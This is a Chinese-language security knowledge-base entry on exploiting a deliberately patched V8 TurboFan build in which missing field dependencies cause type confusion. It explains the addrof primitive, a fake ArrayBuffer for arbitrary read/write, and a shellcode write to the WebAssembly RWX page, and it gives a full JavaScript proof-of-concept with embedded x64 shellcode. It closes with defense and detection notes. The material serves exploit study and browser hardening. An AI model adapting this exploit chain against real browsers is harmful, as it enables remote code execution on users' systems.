---
id: binary-pwn-browser-v8-field-dependency-removal-type-confusion-fake-arraybuffer-wasm
title: V8 TurboFan 字段依赖缺失类型混淆：删除 FieldRepresentation/FieldType dependency + constness 强制 kConst，伪造 ArrayBuffer 任意读写写 WASM RWX
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-field-dependency-removal-type-confusion-fake-arraybuffer-wasm-rce
tags:
- v8
- turbofan
- type-confusion
- dependency
- deoptimize
- checkmaps
- arraybuffer
- arbitrary-read-write
- wasm
- shellcode
- browser
- pwn
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1257
  verified_at: '2026-12-14T15:50:58+08:00'
  notes: 已对照原文核对：挑战补丁删除 FieldRepresentationDependency/FieldTypeDependency 记录并把 constness 强制 kConst，o.c.x 在字段替换为不同布局对象后不 deopt 泄露对象地址，伪造 ArrayBuffer Map 获得任意读写，经 WASM 实例 +0x80 的 RWX 指针写 shellcode，PoC 与原文一致；原文基于带挑战补丁的特定 V8 提交（非真实 CVE/受影响版本区间），未设 affected_versions、cve 留空；未执行原文 PoC。
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-field-dependency-removal-type-confusion-fake-arraybuffer-wasm/
draft: false
kb_aliases:
- V8 dependency 机制
- FieldRepresentationDependency
- FieldTypeDependency
- PropertyConstness kConst
- 属性类型混淆
- 伪造 ArrayBuffer
- WASM RWX shellcode
- o.c.x 地址泄露
---

# 一句话结论

V8 TurboFan 的属性访问优化依赖 `CompilationDependencies` 记录字段的 representation、类型与可变性；当这些 dependency 未被记录（补丁删掉 `FieldRepresentationDependencyOffTheRecord`/`FieldTypeDependencyOffTheRecord` 并把 constness 强制为 `kConst`）时，JIT 代码在对象字段被替换为不同类型后不会 deoptimize：`o.c.x` 会把新对象指针当 double 读出（addrof），再借伪造 ArrayBuffer 的 Map 获得任意读写，最后定位 WebAssembly 实例 `+0x80` 处的 RWX 区写入 shellcode 执行。

# 原理

- **V8 保证类型假设的两种机制**：① 插入 `CheckMaps` 节点，运行时类型不符即 bail out；② 以 dependency 形式把可能影响 map/字段假设的元素记录到 `CompilationDependencies`，代码安装与执行前检查 `IsValid()`，失效则丢弃/去优化。两者缺一，优化代码就可能基于过时的类型假设继续运行。
- **补丁削弱的点**：`AccessInfoFactory::ComputeDataFieldAccessInfo` 中，`details_representation.IsHeapObject()` 分支的 `FieldRepresentationDependencyOffTheRecord` 与统一的 `FieldTypeDependencyOffTheRecord` 被 `#if 0` 删除，且原本 `DependOnFieldConstness` 返回的可变性判断被直接改成 `PropertyConstness::kConst`。结果：字段的 representation/类型变化、字段可写性变化都不再进入依赖表，`DataConstant` 访问信息也不会因字段被改写而失效。
- **类型混淆如何产生**：`leaker(o){ return o.c.x; }` 在 `o.c` 为 `{x:1.1}`（double 字段）时被优化，`o.c.x` 的加载被编译为按 double 读取偏移；随后把 `o.c` 换成 `{y:obj}`，由于缺少字段类型/representation 依赖，代码不 deopt，仍按 double 读取新对象布局中对应偏移的内容——把对象指针（或相邻字段）当浮点数返回，形成信息泄露（addrof）。
- **IR 证据**：TyperLowering 阶段存在两个 `CheckMaps`（分别对应 `o` 与 `o.c`）；到 SimplifiedLowering 只剩对 `o` 的 `CheckMaps`，`o.c` 的检查被 dependency 方式取代——依赖记录一旦缺失，这个“取代”就变成无保护的类型假设。
- **为什么换属性名**：替换 `o.c` 时不能沿用同名字段（如仍用 `{a: ...}`），否则其他依赖/字段布局变化仍会触发 deopt；换成不同属性名（`{y: obj}`）才能稳定命中。
- **伪造 ArrayBuffer**：V8 中 `JSArray` 与 `ArrayBuffer` 都是普通堆对象，布局为 Map/Properties/Elements/Length/BackingStore 等。先泄露一个受控 double 数组对象地址，按其布局在数组内容里伪造 `ArrayBuffer` 的 Map（复制真实 ArrayBuffer 的 Map 字段）与 `backingstore` 字段，再用类型混淆把“伪造对象的地址”当成对象返回（`obj2.d={z:u2d(fake_ab_addr)}` 后 `faker(obj2)`），即得到一个 backingstore 可控的 DataView，实现任意地址读写。
- **WASM RWX**：`WebAssembly.Instance` 对象偏移 `+0x80` 处保存其代码 RWX 区地址。把该地址作为伪造 ArrayBuffer 的 backingstore 读出来，再改写 backingstore 指向 RWX 区，用 DataView 写入 shellcode，调用导出的 wasm 函数即执行。
- **版本相关性**：对象布局、偏移（JSArray elements 相邻性、`+0x40` fake map、`+0x80` RWX 指针）与具体 V8 版本/构建强相关；原文基于 2019 年的 V8 提交与 x64.debug 构建，其他版本需重新标定偏移。

# 触发条件

- V8 构建缺失字段 representation/type dependency 记录（被补丁删除、裁剪或等价实现缺陷），且 constness 判断被弱化。
- 目标函数经 TurboFan 优化，访问的是对象字段（`o.c.x`），且该字段对象在优化后被替换为不同布局的对象。
- 能触发类型混淆读出对象地址（addrof），并能在 JS 堆中布置伪造 ArrayBuffer 的 Map/字段。
- WebAssembly 可用且实例代码区为 RWX（旧版 V8；新版 W^X 需另找可写执行路径）。
- 原文使用 x64.debug d8 与 `--allow-natives-syntax` 辅助调试；实战需按目标版本重算偏移。

# 利用步骤

1. 准备存在依赖缺失的 V8（原文通过给指定提交打补丁实现：删除两处 `unrecorded_dependencies.push_back`、constness 强制 `kConst`，构建 x64.debug）。
2. 泄露对象地址：`obj1={c:{x:1.1}}`，`leaker(o){return o.c.x}` 预热优化；`leak_obj(o){ obj1.c={y:o}; return d2u(leaker(obj1)); }` 返回 `o` 的地址（double 位模式转整数）。
3. 布置伪造 ArrayBuffer：创建 double 数组 `fake_ab`，按真实 ArrayBuffer 布局填充 Map/Properties/Elements/Length/BackingStore 等槽位；泄露 `fake_ab` 地址后，`fake_ab[0]=u2d(fake_ab_addr+0x40)` 指向伪造 Map，`fake_ab[4]` 用于设置 backingstore。
4. 把伪造对象地址写入 `obj2.d={z:u2d(fake_ab_addr)}`，用同样被优化且缺少依赖的 `faker(o){return o.d.w}` 读出，得到 backingstore 可控的 ArrayBuffer，包成 `DataView`。
5. 泄露 WASM RWX：创建 `WebAssembly.Instance`，`leak_obj(wasm_instance)-1` 得实例地址，`+0x80` 处存放 RWX 区指针；先把该指针地址设为 backingstore 读出 RWX 地址。
6. 把 backingstore 改为 RWX 地址，`view.setUint32` 逐字写入 shellcode，调用 wasm 导出函数执行。

# PoC

```javascript
class Memory {
  constructor(){ this.buf=new ArrayBuffer(8); this.f64=new Float64Array(this.buf); this.u32=new Uint32Array(this.buf); }
  d2u(v){ this.f64[0]=v; let t=Array.from(this.u32); return t[1]*0x100000000+t[0]; }
  u2d(v){ let t=[parseInt(v%0x100000000), parseInt((v-t[0])/0x100000000)]; this.u32.set(t); return this.f64[0]; }
}
var mem=new Memory();
var obj1={c:{x:1.1}}, obj2={d:{w:new ArrayBuffer(0x1000)}};
function leaker(o){ return o.c.x; }
function faker(o){ return o.d.w; }
for(var i=0;i<0x5000;i++){ leaker(obj1); }
for(var i=0;i<0x5000;i++){ faker(obj2); }
function leak_obj(o){ obj1.c={y:o}; return mem.d2u(leaker(obj1)); }

var wasm_code=new Uint8Array([0,97,115,109,1,0,0,0,1,133,128,128,128,0,1,96,0,1,127,3,130,128,128,128,0,1,0,6,129,128,128,128,0,0,7,133,128,128,128,0,1,1,97,0,0,10,138,128,128,128,0,1,132,128,128,128,0,0,65,0,11]);
var wasm_instance=new WebAssembly.Instance(new WebAssembly.Module(wasm_code));

// 伪造 ArrayBuffer：map|props|elements|length|backingstore|flags|...
var fake_ab=[mem.u2d(0),mem.u2d(0), mem.u2d(0),mem.u2d(0x1000), mem.u2d(0),mem.u2d(0x2), mem.u2d(0),mem.u2d(0),
             mem.u2d(0),mem.u2d(0x1900042317080808), mem.u2d(0x00000000084003ff),mem.u2d(0), mem.u2d(0),mem.u2d(0), mem.u2d(0),mem.u2d(0)].splice(0);
var fake_ab_addr=leak_obj(fake_ab)-0x80;
var wasm_inst_addr=leak_obj(wasm_instance)-1;
fake_ab[0]=mem.u2d(fake_ab_addr+0x40);          // fake map
fake_ab[4]=mem.u2d(wasm_inst_addr+0x80);        // backingstore -> &RWX ptr
obj2.d={z:mem.u2d(fake_ab_addr)};
var view=new DataView(faker(obj2));
var rwx=mem.d2u(view.getFloat64(0,true));       // 读出 WASM RWX 区地址
fake_ab[4]=mem.u2d(rwx);
var shellcode=[0x90909090,0x90909090,0x782fb848,0x636c6163,0x48500000,0x73752fb8,0x69622f72,0x8948506e,0xc03148e7,0x89485750,0xd23148e6,0x3ac0c748,0x50000030,0x4944b848,0x414c5053,0x48503d59,0x3148e289,0x485250c0,0xc748e289,0x00003bc0,0x050f00];
for(var i=0;i<shellcode.length;i++){ view.setUint32(i*4,shellcode[i],true); }
wasm_instance.exports.a();                       // 执行 shellcode
```

说明：地址偏移（`-0x80`、`+0x40`、`+0x80`、fake Map 常量）与 V8 版本强相关，原文基于特定 2019 年 V8 提交与 x64.debug；换版本需用 `%DebugPrint` 重新标定。PoC 未在本机复跑。

# 变体与关联

- 关联（同类类型混淆利用链）：[[binary-pwn-browser-v8-cve-2018-17463-object-create-side-effect-checkmaps-type-confusion]]、[[binary-pwn-browser-v8-cve-2020-6418-jscall-pop-side-effect-type-confusion-wasm-rce]]、[[binary-pwn-browser-v8-math-expm1-minuszero-type-checkbounds-oob]]（不同根因，同样走到 OOB/类型混淆）。
- 关联（addrof/fakeobj/任意读写通用链）：[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]]。
- 关联（逃逸分析/Phi 类型类）：[[binary-pwn-browser-v8-escape-analysis-mergefields-phi-type-checkbounds-oob]]。
- 边界：新版 V8 的 W^X、指针压缩、沙箱与 Map 校验会改变偏移与可行性；依赖记录完整时该链不成立。

# 检测与防御

- 不要发布删除/裁剪 `CompilationDependencies` 记录或弱化 constness 判断的自定义 V8 构建；升级到修复版本并保持依赖记录完整。
- 启用 V8 沙箱、指针压缩、W^X（WASM 代码区不可写）与相关 hardening，降低伪造 ArrayBuffer/写 RWX 的可行性。
- 检测：渲染进程中异常的类型混淆行为（同一属性先 double 后对象仍走优化代码）、可疑的 DataView 大范围读写、WASM 代码区被写入/执行流跳转、JIT 代码页异常；崩溃栈中出现缺失 CheckMaps 的字段访问模式。
